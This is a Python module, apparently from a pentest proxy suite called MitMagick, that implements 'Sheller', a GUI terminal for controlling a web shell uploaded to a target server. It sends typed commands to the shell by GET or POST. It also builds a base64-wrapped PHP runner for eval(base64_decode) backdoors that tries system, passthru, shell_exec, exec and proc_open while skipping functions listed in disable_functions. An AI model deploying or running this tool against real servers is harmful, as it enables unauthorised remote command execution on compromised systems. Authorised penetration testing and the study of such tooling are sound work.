# ── mitmagick/shell.py ── part of the MitMagick package (assembled by
# mitmagick/__init__.py, which execs these per-concern files into ONE shared
# namespace in order). Names from earlier files (tk, C, requests, …) are
# already defined when this runs; this file is NOT meant to import standalone.

# ─────────────────────────────────────────────
# Shell tooling — mark a node as an uploaded web shell and drive it
# ─────────────────────────────────────────────
def _resolve_shell_url(base_url, name):
    """Resolve a web-shell path entered by the user against a node URL, treating
    the node's full path as a DIRECTORY: a node 'http://h/images' + 'shell.jpg'
    → 'http://h/images/shell.jpg' (not '/shell.jpg'). An absolute path or full
    URL in `name` overrides the base as usual. Query/fragment on the base are
    dropped (they aren't part of a directory path)."""
    name = (name or '').strip()
    if not name:
        return base_url
    pu = urlparse(base_url or '')
    path = pu.path or '/'
    if not path.endswith('/'):
        path += '/'
    base = f'{pu.scheme or "http"}://{pu.netloc}{path}'
    try:
        return urljoin(base, name)
    except Exception:
        dbg_exc('resolving shell url', cat='shell')
        return name


class WebShellDialog(tk.Toplevel):
    """The Sheller: one interactive web-shell window. Its first line holds only
    the controls (URL-Encode / PHP-eval checkboxes and the Options ▾ toolkit);
    everything else — the shell target, every command and all output — lives in a
    single terminal textbox below. When the shell target is unknown (opened empty
    from the Tools menu, or on a non-shell node) the terminal first collects the
    URL / parameter / method in-line, then drops into the '$ ' prompt; a shell
    node starts straight at the prompt. Each command is sent to the shell URL —
    the query string (`?<param>=…`) for GET or the form body for POST — and the
    raw response is printed back, console-style.

    The 'URL Encode Commands' checkbox percent-encodes the command on the wire
    (GET only); 'PHP eval(base64) — POST' targets an
    eval(base64_decode($_POST[param])) backdoor — the operator still types plain
    shell commands and the terminal wraps them in a PHP exec runner (see
    _php_b64_payload). Save in Site Structure (bottom-left) persists every
    interaction run in the session as a node via `on_save`. The window is a plain
    (non-modal) Toplevel so it can stay open and be freely resized."""
    def __init__(self, parent, node: SiteNode, on_save=None):
        """Resolve the shell URL/param from `node`, build the terminal widget and
        bind the line-discipline key handlers. `on_save(SiteNode)` adds a node to
        the graph (Save in Site Structure); when the node carries no shell target
        yet (opened empty from the Tools menu), the terminal first walks the
        operator through URL / parameter / method in-line, then drops into the
        command prompt."""
        super().__init__(parent)
        self.node = node
        self.on_save = on_save
        self.shell_url = self._resolve_url(node)
        self.param = getattr(node, 'shell_param', '') or ''
        self.method = (getattr(node, 'shell_method', 'GET') or 'GET').upper()
        self.encode_var = tk.BooleanVar(value=True)
        # When set, the shell is a PHP eval(base64_decode($_POST[param])) backdoor:
        # the typed command is wrapped in PHP, base64-encoded, and POSTed.
        self.php_b64_var = tk.BooleanVar(value=False)
        self.prompt = '$ '
        self._busy = False
        self._history: list = []
        self._hist_idx = 0
        # Every command transaction (cmd, method, url, request body, status,
        # reason, response body) so Save in Site Structure can persist them all.
        self._interactions: list = []
        # The shell target (URL + command parameter) is set EXCLUSIVELY through
        # Options ▾ ▸ Manage ▸ Set Target (one popup with both fields) — never
        # typed in the box. Until both are set, a typed command is refused with
        # a pointer to Manage.
        self._configured = bool(self.shell_url and self.param)
        self.title('Sheller' + (f' — {self.shell_url}' if self.shell_url else ''))
        # The window chrome (top strip, buttons, scrollbars) follows the app
        # style like every other popup; only the terminal box keeps its own
        # console palette, taken from the active style (Classic → cmd.exe silver
        # on black, Luna → blue PowerShell, Hacker → green phosphor, …) and
        # repainted on a live style switch by _on_style().
        self.configure(bg=C['bg'])
        # Resizable, with the Repeater's dimensions: same opening size (960x720)
        # and the same minimum floor (560x440). Not locked to its content, so the
        # operator can drag it larger for long command output.
        self.minsize(560, 440)
        try:
            self.lift()          # normal (non-transient) window so it edge-tiles
        except tk.TclError:
            pass

        # Top strip (Win9x grey): the 'Sheller' label at the top-left corner and
        # the Options ▾ dropdown at the top-right. Everything else — the shell
        # target, every command and all output — lives in the terminal box below.
        top = tk.Frame(self, bg=C['bg'])
        top.pack(fill='x')
        # A little breathing room between the window's top border and this row.
        tk.Label(top, text='Sheller', bg=C['bg'], fg=C['black'],
                 font=C['font_b']).pack(side='left', padx=6, pady=(6, 3))
        # Options ▾ (top-right) — the Repeater's Encode / Decode · Sign · Crack ·
        # Encrypt · CSRFer · Servitor toolkit plus a Manage section carrying Set
        # Target (one popup with the URL + command parameter) and the URL-Encode
        # / PHP-eval checkboxes. show_media=False → no View section. do_pack=False
        # so it gets the same top gap as the label. Right-click anywhere opens
        # the same menu (wired at the end of __init__).
        self._codec_btn = build_codec_menus(
            top, lambda: [self.txt], side='right', show_media=False,
            do_pack=False, extra_items=self._opts_extra)
        self._codec_btn.pack(side='right', padx=2, pady=(6, 3))

        # Bottom bar: Save in Site Structure in the bottom-left corner — persists
        # every interaction run in this terminal as a node (see _save_site).
        btm = tk.Frame(self, bg=C['bg'])
        btm.pack(side='bottom', fill='x')
        self._save_btn = Btn(btm, text='Save in Site Structure', width=22,
                             command=self._save_site)
        self._save_btn.pack(side='left', padx=4, pady=2)

        # The frame around the terminal carries the style's window colour, so the
        # terminal's sunken border reads against it (the console black stops at
        # the border instead of bleeding into the 4px gutter).
        wrap = tk.Frame(self, bg=C['bg'])
        wrap.pack(fill='both', expand=True, padx=4, pady=4)
        wrap.rowconfigure(0, weight=1)
        wrap.columnconfigure(0, weight=1)
        # The web-shell terminal paints its own console palette from the active
        # style (see _term_palette): a main colour, a dimmer echo, a response
        # colour and an error colour, on the console background. The border
        # matches every other text box (sunken, bd=2, no highlight); wrap='none'
        # keeps long lines on one line, so the horizontal scrollbar below has
        # something to scroll. The sideways pan goes through stable_hscroll (like
        # every other text box): it holds the pan over shorter lines instead of
        # snapping back to their ends, so scrolling up/down stays put.
        term = self._term_palette()
        self.txt = tk.Text(wrap, bg=term['bg'], fg=term['fg'],
                           insertbackground=term['caret'],
                           font=('Courier', 11, 'bold'),
                           wrap='none', relief='sunken', bd=2, padx=6, pady=4,
                           highlightthickness=0)
        # Skip the terminal box in a live restyle walk: _on_style() repaints it
        # from the (new) style's console palette instead of letting the generic
        # old→new colour mapping touch it.
        self.txt._keep_style = True
        vsb = tk.Scrollbar(wrap, command=self.txt.yview)
        hsb = tk.Scrollbar(wrap, orient='horizontal')
        self.txt.config(yscrollcommand=vsb.set)
        self.txt.grid(row=0, column=0, sticky='nsew')
        vsb.grid(row=0, column=1, sticky='ns')
        hsb.grid(row=1, column=0, sticky='ew')
        stable_hscroll(self.txt, hsb)
        self.txt.tag_config('dim', foreground=term['dim'])
        # Server responses and errors each in their own console colour (the whole
        # terminal font is already bold).
        self.txt.tag_config('resp', foreground=term['resp'])
        self.txt.tag_config('err', foreground=term['err'])

        self._banner()
        self._emit_prompt()

        self.txt.bind('<Return>',    self._on_return)
        self.txt.bind('<BackSpace>', self._guard_back)
        self.txt.bind('<Up>',        self._hist_prev)
        self.txt.bind('<Down>',      self._hist_next)
        self.txt.bind('<Home>',      self._go_input_start)
        self.txt.bind('<Key>',       self._guard_key)
        self.txt.bind('<Button-1>',  lambda e: self.after(1, self._maybe_to_input))
        self.txt.focus_set()
        # Right-click anywhere in the terminal opens the same Options ▾ menu,
        # with Copy / Paste folded in for the box under the cursor — exactly the
        # Repeater's behaviour (bind_rightclick_menu keeps any widget that
        # already owns <Button-3>, so the terminal's line-discipline stays).
        bind_rightclick_menu(self, self._codec_btn.open_menu)

        self.update_idletasks()
        px = parent.winfo_rootx() + parent.winfo_width() // 2 - 480
        py = parent.winfo_rooty() + parent.winfo_height() // 2 - 360
        self.geometry(f'960x720+{max(px, 0)}+{max(py, 0)}')
        # Opens at the first line / column (the caret stays at the prompt).
        self.after_idle(lambda: text_view_home(self.txt))

    # ── style ──
    @staticmethod
    def _term_palette() -> dict:
        """The active style's Sheller-console palette (bg/fg/dim/resp/err/caret),
        falling back to the classic cmd.exe silver-on-black if a style predates
        the key."""
        return C.get('terminal') or {
            'bg': '#000000', 'fg': '#c0c0c0', 'dim': '#808080',
            'resp': '#ffffff', 'err': '#ff5555', 'caret': '#c0c0c0'}

    def _on_style(self):
        """Repaint the terminal box from the (new) style's console palette on a
        live style switch. The window chrome is handled by the generic restyle
        walk; only this one box carries _keep_style, so it is repainted here."""
        term = self._term_palette()
        try:
            self.txt.configure(bg=term['bg'], fg=term['fg'],
                               insertbackground=term['caret'])
            self.txt.tag_config('dim', foreground=term['dim'])
            self.txt.tag_config('resp', foreground=term['resp'])
            self.txt.tag_config('err', foreground=term['err'])
        except tk.TclError:
            pass

    @staticmethod
    def _resolve_url(node: SiteNode) -> str:
        """The shell's request URL. The shell node's own URL already IS the
        resolved shell location (built when the node was created), so just use
        it — minus any '#shell-N' disambiguation fragment we appended.
        wire_url, never the bare graph key, so a shell created under a non-GET
        proxied node never carries a ' [METHOD]' suffix into the request. An
        empty/placeholder node (opened from the Tools menu) yields '' → setup
        mode asks for the target in-line."""
        return ((getattr(node, 'wire_url', '') or getattr(node, 'url', '') or '')
                .split('#', 1)[0])

    # ── terminal text plumbing ──
    def _banner(self):
        """Print the intro banner. When the target is known it names it; when not,
        it points the operator at Options ▾ ▸ Manage to set it (the target is
        never typed in the box)."""
        if self._configured:
            self.txt.insert(
                'end',
                'MitMagick Sheller\n'
                f'Target : {self.shell_url}\n'
                f'Param  : {self.param}  ({self.method})\n'
                'Type a command and press Enter — output is the raw server '
                'response.\n\n',
                'dim')
        else:
            self.txt.insert(
                'end',
                'MitMagick Sheller\n'
                'No shell target set — open Options ▾ ▸ Manage ▸ Set Target to '
                'point the terminal at your uploaded shell (URL + command '
                'parameter), then type commands here.\n\n',
                'dim')

    def _sys(self, msg: str):
        """Print a dim system line directly above the current prompt (so a
        half-typed command and its prompt are left intact)."""
        self.txt.insert(self.txt.index('input linestart'), msg + '\n', ('dim',))
        self.txt.see('end')

    # ── Options ▾ ▸ Manage ──
    def _opts_extra(self):
        """The Sheller's own Options ▾ rows: a Manage section with Set Target
        (one popup carrying both the URL and the command parameter) and the
        URL-Encode / PHP-eval checkboxes (ticked marks that reopen the menu so
        the state shows)."""
        rows = [(divider('Manage'), None),
                ('Set Target', self._set_target)]
        rows += mark_rows([('encode', 'URL Encode Commands')],
                          lambda _k: self.encode_var.get(),
                          lambda _k: self._toggle_encode())
        rows += mark_rows([('php', 'PHP eval(base64)')],
                          lambda _k: self.php_b64_var.get(),
                          lambda _k: self._toggle_php())
        return rows

    def _toggle_encode(self):
        """Flip URL-Encode and reopen the menu so the tick refreshes."""
        self.encode_var.set(not self.encode_var.get())
        self._codec_btn.open_menu()

    def _toggle_php(self):
        """Flip PHP eval(base64) mode and reopen the menu so the tick refreshes."""
        self.php_b64_var.set(not self.php_b64_var.get())
        self._codec_btn.open_menu()

    def _set_target(self):
        """Set the shell URL and command parameter together in a single popup
        (Options ▾ ▸ Manage). Both fields are shown at once; OK applies both,
        Cancel leaves the target untouched."""
        vals = ask_fields('Set Target',
                          [('Shell URL:', self.shell_url),
                           ('Command parameter:', self.param)],
                          parent=self)
        if vals is None:
            return
        self.shell_url = vals[0].strip()
        self.param = vals[1].strip()
        self.title('Sheller' + (f' — {self.shell_url}' if self.shell_url else ''))
        self._config_changed()

    def _config_changed(self):
        """Apply a menu-driven URL/param change (Options ▾ ▸ Manage): refresh the
        configured flag and note the new target above the prompt."""
        self._configured = bool(self.shell_url and self.param)
        if self._configured:
            self._sys(f'[target: {self.method} {self.shell_url}  '
                      f'({self.param}=…)]')
        else:
            self._sys('[target incomplete — set both URL and parameter in '
                      'Options ▾ ▸ Manage ▸ Set Target]')

    def _emit_prompt(self):
        """Write a fresh prompt and anchor the editable input region at it."""
        self.txt.insert('end', self.prompt)
        self.txt.mark_set('insert', 'end')
        self.txt.mark_set('input', 'insert')
        self.txt.mark_gravity('input', 'left')
        self.txt.see('end')

    def _current_command(self) -> str:
        """The text the operator has typed after the current prompt."""
        return self.txt.get('input', 'end').rstrip('\n')

    def _replace_input(self, text: str):
        """Replace the current input line with `text` (used by history recall)."""
        self.txt.delete('input', 'end')
        self.txt.insert('end', text)
        self.txt.mark_set('insert', 'end')
        self.txt.see('end')

    # ── key handlers (a tiny line discipline over the Text widget) ──
    def _guard_back(self, _e=None):
        """Stop Backspace from eating the prompt or earlier output."""
        if self._busy or self.txt.compare('insert', '<=', 'input'):
            return 'break'

    def _go_input_start(self, _e=None):
        """Home jumps to the start of the editable input, not the line."""
        self.txt.mark_set('insert', 'input')
        return 'break'

    def _maybe_to_input(self):
        """After a click in the read-only region, snap the caret back to input."""
        if self.txt.compare('insert', '<', 'input'):
            self.txt.mark_set('insert', 'end')

    def _guard_key(self, e):
        """Keep edits inside the input line and freeze input while a command is
        in flight (Ctrl-combos like copy still pass through)."""
        # Control held → let shortcuts through; Esc deselects the terminal.
        if e.state & 0x4 or e.keysym == 'Escape':
            return None
        if self._busy:
            return 'break'
        if e.char and e.char.isprintable() and \
                self.txt.compare('insert', '<', 'input'):
            self.txt.mark_set('insert', 'end')
        return None

    def _on_return(self, _e=None):
        """Enter: take the typed command, echo a newline and run it. clear/cls are
        handled locally (they only wipe this terminal's screen — cosmetic, nothing
        on the wire). Anything else, including exit/quit, is sent to the server:
        the window is closed via its title-bar ✕, never by a typed command, so a
        command meant for the remote host (which could be stateful) is never
        swallowed by the terminal."""
        if self._busy:
            return 'break'
        cmd = self._current_command()
        self.txt.mark_set('insert', 'end')
        self.txt.insert('end', '\n')
        if not cmd.strip():
            self._emit_prompt()
            return 'break'
        # No shell target yet → refuse the command and point at Options ▸ Manage
        # (the target is set there, never typed in the box). 'clear'/'cls' still
        # work so the screen can be wiped.
        if not self._configured and cmd.strip().lower() not in ('clear', 'cls'):
            self.txt.insert(
                'end',
                'No shell target set — use Options ▾ ▸ Manage ▸ Set Target '
                'first.\n', ('dim',))
            self._emit_prompt()
            return 'break'
        self._history.append(cmd)
        self._hist_idx = len(self._history)
        if cmd.strip().lower() in ('clear', 'cls'):
            self._clear()
            return 'break'
        self._run(cmd)
        return 'break'

    def _clear(self):
        """Local 'clear'/'cls': wipe the terminal back to the permanent banner
        and a fresh prompt. Nothing is sent to the server."""
        self.txt.delete('1.0', 'end')
        self._banner()
        self._emit_prompt()

    def _hist_prev(self, _e=None):
        """Up: recall the previous command from history into the input line."""
        if self._busy or not self._history:
            return 'break'
        self._hist_idx = max(0, self._hist_idx - 1)
        self._replace_input(self._history[self._hist_idx])
        return 'break'

    def _hist_next(self, _e=None):
        """Down: recall the next command (or clear past the newest)."""
        if self._busy or not self._history:
            return 'break'
        self._hist_idx = min(len(self._history), self._hist_idx + 1)
        self._replace_input('' if self._hist_idx >= len(self._history)
                            else self._history[self._hist_idx])
        return 'break'

    # ── request / response ──
    def _build_url(self, cmd: str) -> str:
        """Build the GET URL carrying `cmd` in the shell's command parameter,
        percent-encoding the value only when 'URL Encode Commands' is ticked."""
        value = quote(cmd, safe='') if self.encode_var.get() else cmd
        sep = '&' if urlparse(self.shell_url).query else '?'
        return f'{self.shell_url}{sep}{self.param}={value}'

    def _php_b64_payload(self, cmd: str) -> str:
        """Build the POST value for an eval(base64_decode($_POST[param])) shell so
        the operator types plain shell commands and gets their output back.

        The command is base64-encoded (to sidestep quoting) and wrapped in a PHP
        runner that executes it through whichever exec function is actually
        available — system → passthru → shell_exec → exec → proc_open — skipping
        any listed in disable_functions (function_exists() alone returns true for
        disabled funcs, so we also check the list). If none are usable it prints a
        clear notice with disable_functions, instead of a silent empty 200. The
        whole runner is then base64-encoded for the server's outer base64_decode."""
        b64 = base64.b64encode(cmd.encode('utf-8', 'surrogateescape')).decode()
        php = (
            '$c=base64_decode("' + b64 + '");'
            '$x=",".str_replace(" ","",(string)ini_get("disable_functions")).",";'
            'if(function_exists("system")&&strpos($x,",system,")===false){system($c);}'
            'elseif(function_exists("passthru")&&strpos($x,",passthru,")===false){passthru($c);}'
            'elseif(function_exists("shell_exec")&&strpos($x,",shell_exec,")===false){echo shell_exec($c);}'
            'elseif(function_exists("exec")&&strpos($x,",exec,")===false){exec($c,$o);echo implode(chr(10),$o);}'
            'elseif(function_exists("proc_open")&&strpos($x,",proc_open,")===false){'
            '$p=proc_open($c,array(1=>array("pipe","w"),2=>array("pipe","w")),$pp);'
            'if(is_resource($p)){echo stream_get_contents($pp[1]).stream_get_contents($pp[2]);proc_close($p);}}'
            'else{echo "[no exec function available — disable_functions=".$x."]";}'
        )
        return base64.b64encode(php.encode()).decode()

    def _run(self, cmd: str):
        """Send the command on a background thread so the UI stays responsive.
        The transport is chosen in this order: PHP eval(base64) mode POSTs the
        base64-wrapped payload; otherwise the shell's own method (set at creation)
        decides — POST sends the command in the form body, GET puts it in the
        query param (see _php_b64_payload / _build_url)."""
        self._busy = True
        if self.php_b64_var.get():
            method, url, data = 'POST', self.shell_url, {
                self.param: self._php_b64_payload(cmd)}
        elif self.method == 'POST':
            method, url, data = 'POST', self.shell_url, {self.param: cmd}
        else:
            method, url, data = 'GET', self._build_url(cmd), None
        _pu = urlparse(url)
        dbg_info('shell command send', cat='shell', method=method,
                 host=_pu.netloc, path=_pu.path or '/',
                 encoded=bool(self.encode_var.get()),
                 php_b64=bool(self.php_b64_var.get()))

        def work():
            """Worker: perform the request and hand the parsed result to the UI."""
            is_err, out, status, reason, body, hist = self._fetch(method, url, data)
            if not self.winfo_exists():
                return
            self.after(0, lambda: self._done(cmd, method, url, data, is_err, out,
                                              status, reason, body, hist))

        threading.Thread(target=work, daemon=True).start()

    def _fetch(self, method: str, url: str, data=None):
        """Send the request (GET, or POST with form `data`) and return
        (is_error, display_text, status, reason, raw_body, hist): the response
        parsed into clean command output (or a concise error message), the raw
        HTTP facts so the caller can print and record the transaction, and
        `hist` = (raw_request, response, raw_response) for the proxy History
        (None when nothing was sent)."""
        if not REQUESTS_AVAILABLE:
            dbg_warn('shell send skipped: requests not installed', cat='shell')
            return (True, 'requests not installed: pip install requests',
                    None, '', '', None)
        try:
            if method == 'POST':
                r = requests.post(url, data=data, timeout=20, verify=False,
                                  allow_redirects=True)
            else:
                r = requests.get(url, timeout=20, verify=False, allow_redirects=True)
        except Exception as ex:
            dbg_exc('shell request failed', cat='shell', method=method)
            return True, f'request error: {ex}', None, '', '', None
        body = r.text or ''
        dbg_ok('shell response', cat='shell', method=method,
               status=r.status_code, body_len=len(body))
        is_err, out = self._parse_output(r.status_code, r.reason, body)
        # The full request actually sent (headers + body) and the raw response,
        # recorded into the proxy History on the UI thread (see _done).
        hist = (self._raw_request(r), r, format_raw_response(r))
        return is_err, out, r.status_code, r.reason, body, hist

    def _raw_request(self, r) -> str:
        """The full HTTP request actually sent — request line, every header and
        the body — rebuilt from the requests PreparedRequest, so the proxy
        History shows the Sheller's traffic byte-for-byte (like the Repeater)."""
        req = getattr(r, 'request', None)
        if req is None:
            return ''
        pu = urlparse(req.url or self.shell_url)
        path = (pu.path or '/') + (('?' + pu.query) if pu.query else '')
        lines = [f'{(req.method or "GET")} {path} HTTP/1.1']
        lines += [f'{k}: {v}' for k, v in dict(req.headers or {}).items()]
        body = req.body
        if isinstance(body, bytes):
            body = body.decode('utf-8', 'replace')
        head = '\n'.join(lines)
        return head + (('\n\n' + body) if body else '')

    # Interpreter (PHP) error signatures that can appear inside a 200 response.
    _ERR_RE = re.compile(r'(?i)\b(Parse error|Fatal error|Warning|'
                         r'Uncaught\s+\w*\s*error)\b')

    @staticmethod
    def _looks_html(s: str) -> bool:
        """Heuristic: does the response body look like HTML rather than the raw
        stdout of a command?"""
        low = s.lower()
        return any(t in low for t in ('<!doctype html', '<html', '<br', '</',
                                      '<b>', '<p>', '<h1'))

    @staticmethod
    def _html_to_text(s: str) -> str:
        """Strip HTML to readable text: drop script/style, turn block/break tags
        into newlines, remove the rest, decode entities and tidy blank lines."""
        t = re.sub(r'(?is)<(script|style)\b.*?</\1>', '', s)
        t = re.sub(r'(?i)<br\s*/?>', '\n', t)
        t = re.sub(r'(?i)</(p|div|h[1-6]|tr|li|address|pre)>', '\n', t)
        t = re.sub(r'(?s)<[^>]+>', '', t)
        t = _html.unescape(t)
        t = re.sub(r'[ \t]+\n', '\n', t)
        t = re.sub(r'\n{3,}', '\n\n', t)
        return t.strip()

    def _parse_output(self, status, reason, body: str):
        """Parse a raw web-shell HTTP response into (is_error, display_text).

        - An interpreter error in the body (PHP Fatal/Parse/Warning/Uncaught) is
          surfaced as a single 'Error: …' line (HTML stripped, stack trace cut).
        - An HTTP 4xx/5xx is reported as 'Error: HTTP <code> <reason> — <detail>'
          using the server error page's first descriptive line.
        - Otherwise the command output is shown verbatim (like a real shell), so
          output that legitimately contains markup isn't mangled."""
        raw = body or ''
        # 1) Interpreter error anywhere in the response → concise error line.
        if self._ERR_RE.search(raw):
            clean = self._html_to_text(raw) if self._looks_html(raw) else raw
            m = self._ERR_RE.search(clean)
            snippet = (clean[m.start():] if m else clean)
            snippet = re.split(r'(?i)\bStack trace:', snippet)[0].strip()
            return True, 'Error: ' + ' '.join(snippet.split())
        # 2) HTTP-level error → status line + first meaningful detail.
        if status is not None and status >= 400:
            clean = self._html_to_text(raw) if self._looks_html(raw) else raw.strip()
            detail = ''
            for line in clean.splitlines():
                line = line.strip()
                if (line and not line.lower().startswith(str(status))
                        and line.lower() != (reason or '').lower()):
                    detail = line
                    break
            msg = f'Error: HTTP {status} {reason}'.rstrip()
            if detail:
                msg += f' — {detail}'
            return True, msg
        # 3) Success → raw stdout (trailing newline trimmed; re-added on print).
        out = raw.rstrip('\n')
        if not out.strip():
            return False, f'[HTTP {status} {reason} — empty response]'
        return False, out

    def _done(self, cmd, method, url, data, is_err, out, status, reason, body,
              hist=None):
        """Print the parsed output (bold bright red on error, bold bright cyan on
        a server response), record the transaction for Save in Site Structure,
        save the full request/response in the proxy History, and re-prompt."""
        if out and not out.endswith('\n'):
            out += '\n'
        self.txt.insert('end', out, ('err',) if is_err else ('resp',))
        # Record the raw transaction so Save in Site Structure can persist it.
        req_body = ''
        if isinstance(data, dict):
            req_body = '&'.join(f'{k}={v}' for k, v in data.items())
        self._interactions.append({
            'cmd': cmd, 'method': method, 'url': url, 'request_body': req_body,
            'status': status, 'reason': reason or '', 'body': body or ''})
        # Save the full request (headers + body) and response in the proxy
        # History, tagged 'sheller' (Type column shows H) — like the Repeater.
        if hist is not None:
            raw, resp, text = hist
            record_history(raw, self.shell_url, resp, text, 'sheller')
        self._busy = False
        self._emit_prompt()

    # ── Save in Site Structure ──
    def _save_site(self):
        """Persist EVERY interaction run in this terminal as a node in the site
        structure (one per command), parented to the shell's URL so they nest
        together. Needs an on_save hook (present when opened from the app); each
        node carries the command, the request it sent and the response it got."""
        if not self._interactions:
            messagebox.showinfo(
                'Sheller', 'No interactions to save yet — run a command first.',
                parent=self)
            return
        if not self.on_save:
            messagebox.showinfo(
                'Sheller',
                'This Sheller was opened without a site structure to save into.',
                parent=self)
            return
        parent_url = (self.shell_url or '').split('#', 1)[0] or None
        saved = 0
        for i, it in enumerate(self._interactions, 1):
            base = (it['url'] or '').split('#', 1)[0]
            node = SiteNode(url=f'{base}#sheller-{i}', node_type='endpoint')
            node.req_method = it['method']
            node.req_url = base
            node.req_headers = {}
            node.req_body = it.get('request_body') or ''
            node.status_code = node.resp_status = it['status'] or 0
            node.resp_reason = it['reason']
            node.resp_headers = {}
            node.resp_body = node.raw_html = it['body']
            node.content_type = ''
            node.title = (it['cmd'] or base)[:80]
            node.parent_url = parent_url
            node.scanned = True
            node.edited = True
            try:
                self.on_save(node)
                saved += 1
            except Exception:
                dbg_exc('saving sheller interaction to site', cat='shell')
        dbg_ok('sheller interactions saved', cat='shell', saved=saved,
               total=len(self._interactions))
        self._sys(f'[saved {saved} interaction(s) to Site Structure]')


